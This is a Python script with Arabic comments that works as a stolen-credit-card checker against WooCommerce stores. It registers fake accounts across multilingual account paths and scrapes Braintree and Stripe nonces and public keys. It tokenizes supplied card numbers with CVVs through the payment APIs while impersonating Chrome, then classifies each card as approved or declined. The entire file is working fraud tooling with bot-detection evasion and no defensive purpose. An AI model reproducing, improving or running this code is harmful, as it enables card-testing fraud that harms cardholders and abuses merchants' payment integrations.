import re
import os
import base64
import random
import string
import uuid
from urllib.parse import urlparse
from curl_cffi import requests as creq
from fake_useragent import UserAgent
from faker import Faker

ua_gen = UserAgent()
fake = Faker()

# ═══════════════ 1. جميع مسارات التسجيل بكل اللغات ═══════════════
REG_PATHS = [
    # English
    "/my-account/", "/account/", "/register/", "/signup/",
    # Spanish
    "/mi-cuenta/", "/cuenta/", "/registro/", "/registrarse/",
    # Italian
    "/mio-account/", "/registrati/", "/iscrizione/",
    # French
    "/mon-compte/", "/compte/", "/inscription/", "/creer-un-compte/",
    # German
    "/mein-konto/", "/konto/", "/registrieren/", "/anmelden/",
    # Portuguese
    "/minha-conta/", "/conta/", "/cadastro/",
    # Turkish
    "/hesabim/", "/hesap/", "/kayit/", "/uye-ol/",
    # Russian
    "/moy-akkaunt/", "/lichnyy-kabinet/", "/registratsiya/"
]

# ═══════════════ 2. جميع مسارات الدفع بكل اللغات ═══════════════
PAYMENT_PATHS = [
    # --- English ---
    "/my-account/add-payment-method/", "/account/add-payment-method/",
    "/my-account/payment-methods/", "/account/payment-methods/",
    "/add-payment-method/",
    
    # --- Spanish (مثل Literup) ---
    "/mi-cuenta/add-payment-method/", "/mi-cuenta/payment-methods/",
    "/mi-cuenta/anadir-metodo-de-pago/", "/mi-cuenta/agregar-metodo-de-pago/",
    "/mi-cuenta/metodos-de-pago/", "/cuenta/anadir-metodo-de-pago/",
    
    # --- Italian ---
    "/mio-account/add-payment-method/", "/mio-account/payment-methods/",
    "/mio-account/aggiungi-metodo-di-pagamento/", "/mio-account/metodi-di-pagamento/",
    "/account/aggiungi-metodo-di-pagamento/", "/account/metodi-di-pagamento/",
    
    # --- French ---
    "/mon-compte/add-payment-method/", "/mon-compte/payment-methods/",
    "/mon-compte/ajouter-un-moyen-de-paiement/", "/mon-compte/moyens-de-paiement/",
    "/compte/ajouter-un-moyen-de-paiement/", "/compte/moyens-de-paiement/",
    
    # --- German ---
    "/mein-konto/add-payment-method/", "/mein-konto/payment-methods/",
    "/mein-konto/zahlungsmethode-hinzufugen/", "/mein-konto/zahlungsmethoden/",
    "/konto/zahlungsmethode-hinzufugen/", "/konto/zahlungsmethoden/",
    
    # --- Portuguese ---
    "/minha-conta/add-payment-method/", "/minha-conta/payment-methods/",
    "/minha-conta/adicionar-metodo-de-pagamento/", "/minha-conta/metodos-de-pagamento/",
    
    # --- Turkish ---
    "/hesabim/add-payment-method/", "/hesabim/odeme-yontemi-ekle/", "/hesabim/odeme-yontemleri/",
    
    # --- Russian ---
    "/moy-akkaunt/dobavit-sposob-oplaty/", "/moy-akkaunt/sposoby-oplaty/",
    "/lichnyy-kabinet/dobavit-sposob-oplaty/", "/lichnyy-kabinet/sposoby-oplaty/"
]

def gen_random_email():
    return f"test{random.randint(10000,99999)}{''.join(random.choices(string.ascii_lowercase, k=5))}@gmail.com"

def extract_stripe_nonce(html):
    patterns = [
        r'"createAndConfirmSetupIntentNonce"\s*:\s*"([^"]+)"',
        r'wc_stripe_params\s*=\s*\{[^}]*"ajax_nonce"\s*:\s*"([^"]+)"',
        r'wc_stripe_upe_params\s*=\s*\{[^}]*"createAndConfirmSetupIntentNonce"\s*:\s*"([^"]+)"',
        r'wc_stripe_upe_params\s*=\s*\{[^}]*"ajax_nonce"\s*:\s*"([^"]+)"',
        r'"ajax_nonce"\s*:\s*"([a-f0-9]+)"',
        r'name="_ajax_nonce"[^>]*value="([^"]+)"'
    ]
    for p in patterns:
        m = re.search(p, html)
        if m: return m.group(1)
    return None

def check_gateway(base_url, card):
    base_url = base_url.strip().rstrip('/')
    if 'my-account' in base_url or 'account' in base_url or 'payment' in base_url or 'cuenta' in base_url or 'compte' in base_url or 'konto' in base_url:
        parsed = urlparse(base_url)
        base_url = f"{parsed.scheme}://{parsed.netloc}"
    if not base_url.startswith('http'): base_url = 'https://' + base_url

    parts = card.split('|')
    if len(parts) != 4: return "ERROR", "Invalid Card Format", "None"
    n, mm, yy, cvc = parts[0], parts[1].zfill(2), parts[2], parts[3]
    if len(yy) == 4: yy = yy[2:]

    def try_registration(reg_path):
        session = creq.Session(impersonate="chrome120")
        session.headers.update({
            'user-agent': ua_gen.random,
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
            'accept-language': 'en-US,en;q=0.9',
        })
        
        try:
            url = f"{base_url}{reg_path}"
            resp = session.get(url, timeout=10, allow_redirects=True)
            
            if resp.status_code == 404: return None

            reg_nonce_match = re.search(r'name="woocommerce-register-nonce" value="([^"]+)"', resp.text)
            if not reg_nonce_match: return None

            email = gen_random_email()
            fake_name = fake.name()
            
            reg_data = {
                'email': email,
                'woocommerce-register-nonce': reg_nonce_match.group(1),
                '_wp_http_referer': reg_path,
                'register': 'Register',
                'billing_first_name': fake_name.split()[0],
                'billing_last_name': fake_name.split()[-1],
            }
            reg_resp = session.post(url, data=reg_data, timeout=10)
            
            if 'already registered' in reg_resp.text.lower() or 'già registrato' in reg_resp.text.lower() or 'ya registrado' in reg_resp.text.lower() or 'déjà enregistré' in reg_resp.text.lower():
                return "REG_FAIL", "Email Exist", "None"
            
            is_logged_in = any(c.startswith('wordpress_logged_in_') for c in session.cookies.keys())
            if not is_logged_in and 'logout' not in reg_resp.text.lower() and 'déconnexion' not in reg_resp.text.lower():
                pass

            # هنا الأداة هتجرب كل مسارات الدفع بكل اللغات، مهما كان مسار التسجيل
            for pay_path in PAYMENT_PATHS:
                pay_url = f"{base_url}{pay_path}"
                try: pay_resp = session.get(pay_url, timeout=10)
                except: continue
                
                if 'login' in pay_resp.url: continue
                    
                # ---- Braintree ----
                add_nonce_match = re.search(r'name="woocommerce-add-payment-method-nonce" value="([^"]+)"', pay_resp.text)
                bt_token_match = re.search(r'var wc_braintree_client_token = \["([^"]+)"\];', pay_resp.text)
                if add_nonce_match and bt_token_match:
                    try:
                        dec_token = base64.b64decode(bt_token_match.group(1)).decode('utf-8')
                        auth_fingerprint = re.search(r'"authorizationFingerprint":"([^"]+)"', dec_token).group(1)
                    except: return "ERROR", "Failed to decode BT Token", "Braintree"

                    bt_headers = {'authority': 'payments.braintree-api.com', 'authorization': f'Bearer {auth_fingerprint}', 'braintree-version': '2018-05-10', 'content-type': 'application/json'}
                    bt_payload = {'clientSdkMetadata': {'source': 'client', 'integration': 'custom', 'sessionId': str(uuid.uuid4())}, 'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token } }', 'variables': {'input': {'creditCard': {'number': n, 'expirationMonth': mm, 'expirationYear': yy, 'cvv': cvc}, 'options': {'validate': False}}}, 'operationName': 'TokenizeCreditCard'}
                    bt_resp = creq.post('https://payments.braintree-api.com/graphql', headers=bt_headers, json=bt_payload, impersonate="chrome120", timeout=10)
                    
                    bt_json = bt_resp.json()
                    if 'errors' in bt_json: return "DECLINE", bt_json['errors'][0]['message'][:40], "Braintree"
                    bt_nonce = bt_json['data']['tokenizeCreditCard']['token']

                    pay_data = {'payment_method': 'braintree_cc', 'braintree_cc_nonce_key': bt_nonce, 'woocommerce-add-payment-method-nonce': add_nonce_match.group(1), '_wp_http_referer': pay_path, 'woocommerce_add_payment_method': '1'}
                    final_resp = session.post(pay_url, data=pay_data, timeout=10)
                    text = final_resp.text
                    
                    if 'Payment method successfully added.' in text or 'Metodo di pagamento aggiunto' in text or 'Método de pago añadido' in text or 'Moyen de paiement ajouté' in text or 'Zahlungsmethode erfolgreich hinzugefügt' in text:
                        return "APPROVED", "Approved", "Braintree"
                    reason_match = re.search(r'Reason:\s*(.+?)\s*</li>', text, re.IGNORECASE)
                    if reason_match: return "DECLINE", reason_match.group(1).strip()[:50], "Braintree"
                    if 'risk_threshold' in text: return "RISK", "Risk Threshold", "Braintree"
                    return "DECLINE", "Unknown Braintree Response", "Braintree"

                # ---- Stripe ----
                pk_match = re.search(r'(pk_live_[A-Za-z0-9]{20,})', pay_resp.text)
                if pk_match:
                    ajax_nonce = extract_stripe_nonce(pay_resp.text)
                    if ajax_nonce:
                        muid = session.cookies.get('__stripe_mid', str(uuid.uuid4()))
                        sid = session.cookies.get('__stripe_sid', str(uuid.uuid4()))
                        stripe_data = {
                            'billing_details[email]': email, 'billing_details[address][country]': 'GB', 'type': 'card',
                            'card[number]': n, 'card[cvc]': cvc, 'card[exp_year]': yy, 'card[exp_month]': mm,
                            'allow_redisplay': 'unspecified', 'payment_user_agent': 'stripe.js/93f05f1211; stripe-js-v3/93f05f1211; payment-element; deferred-intent',
                            'referrer': base_url, 'time_on_page': str(random.randint(15000, 90000)),
                            'client_attribution_metadata[client_session_id]': str(uuid.uuid4()),
                            'client_attribution_metadata[merchant_integration_source]': 'elements',
                            'client_attribution_metadata[merchant_integration_subtype]': 'payment-element',
                            'client_attribution_metadata[merchant_integration_version]': '2021',
                            'guid': 'a476acea-d58c-4f2c-9e6d-8ea49c13cfe4ab84ea', 'muid': muid, 'sid': sid, 'key': pk_match.group(1)
                        }
                        pm_resp = creq.post('https://api.stripe.com/v1/payment_methods', data=stripe_data, headers={'origin': 'https://js.stripe.com', 'referer': 'https://js.stripe.com/'}, impersonate="chrome120", timeout=10)
                        
                        if pm_resp.status_code == 200:
                            pm_id = pm_resp.json().get('id')
                            ajax_data = {'action': 'wc_stripe_create_and_confirm_setup_intent', 'wc-stripe-payment-method': pm_id, 'wc-stripe-payment-type': 'card', '_ajax_nonce': ajax_nonce}
                            ajax_resp = session.post(f"{base_url}/wp-admin/admin-ajax.php", data=ajax_data, timeout=10)
                            
                            try:
                                ajax_json = ajax_resp.json()
                                if ajax_json.get('success') is True: 
                                    return "APPROVED", "Approved", "Stripe"
                                else:
                                    err_data = ajax_json.get('data', {})
                                    err_msg = str(err_data) if not isinstance(err_data, dict) else str(err_data.get('error', 'Declined'))
                                    err_msg = re.sub(r'<[^>]+>', '', err_msg).strip()
                                    return "DECLINE", err_msg[:80] or "Declined", "Stripe"
                            except:
                                clean_text = re.sub(r'<[^>]+>', ' ', ajax_resp.text).strip()
                                clean_text = re.sub(r'\s+', ' ', clean_text)
                                low_text = clean_text.lower()
                                
                                if 'declined' in low_text or 'refused' in low_text: 
                                    return "DECLINE", "Card Declined", "Stripe"
                                if 'authentication' in low_text or '3ds' in low_text or 'action' in low_text: 
                                    return "APPROVED", "3DS Required (Live)", "Stripe"
                                
                                return "DECLINE", f"Stripe: {clean_text[:60]}", "Stripe"
                        else:
                            return "DECLINE", pm_resp.json().get('error', {}).get('message', 'PM Error')[:50], "Stripe"

            return "NO_GW", "No Payment Gateway Found", "None"
        except Exception as e:
            return "ERROR", str(e)[:30], "None"

    for reg_path in REG_PATHS:
        res = try_registration(reg_path)
        if res: return res
    return "NOT_STORE", "Not a Store", "None"
